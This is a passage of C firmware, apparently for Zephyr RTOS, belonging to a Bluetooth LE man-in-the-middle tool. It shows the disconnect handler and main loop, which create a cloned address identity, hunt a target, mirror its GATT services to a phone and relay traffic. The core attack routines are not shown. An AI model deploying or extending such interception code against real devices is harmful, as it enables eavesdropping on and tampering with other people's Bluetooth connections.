		bt_conn_unref(target_conn); target_conn = NULL;
		k_work_cancel_delayable(&disc_work);
		k_work_cancel_delayable(&mirror_work);
		start_hunting();
	} else if (conn == phone_conn) {
		LOG_INF("phone disconnected (%d)", reason);
		bt_conn_unref(phone_conn); phone_conn = NULL;
		if (target_conn) start_clone_adv();
	}
}

BT_CONN_CB_DEFINE(conn_callbacks) = { .connected = connected, .disconnected = disconnected };

int main(void)
{
	gpio_pin_configure_dt(&led_r, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_g, GPIO_OUTPUT_INACTIVE);
	gpio_pin_configure_dt(&led_b, GPIO_OUTPUT_INACTIVE);

	int err = bt_enable(NULL);
	if (err) { LOG_ERR("bt_enable failed (%d)", err); return 0; }
	LOG_INF("generic MITM (phase 1+2: discover+mirror+clone) up");

	/* ensure a 2nd identity exists for the address clone */
	bt_addr_le_t ids[CONFIG_BT_ID_MAX]; size_t id_count = CONFIG_BT_ID_MAX;
	bt_id_get(ids, &id_count);
	if (id_count < 2) bt_id_create(NULL, NULL);

	start_hunting();

	bool dumped = false;
	while (1) {
		k_sleep(K_SECONDS(5));
		LOG_INF("state: target=%s svcs=%d chars=%d mirror=%d(attrs=%d ok=%d fail=%d) phone=%s relay=%d subs fwd=%u drop=%u",
			target_conn ? "held" : "-", n_svcs, n_chars, mirror_built,
			mirror_attrs, mirror_ok, mirror_fail, phone_conn ? "yes" : "-",
			n_subs, relay_fwd, relay_drop);
		if (mirror_built) LOG_INF("  relay rx=%u fwd=%u drop=%u  cached=%u  phone_wr=%u(err=%u)  target_mtu=%u",
			relay_rx, relay_fwd, relay_drop, n_cached, fwd_writes, fwd_wr_err,
			target_conn ? bt_gatt_get_mtu(target_conn) : 0);
		if (mirror_built && !dumped) { dump_local_gatt(); dumped = true; }
	}
	return 0;
}
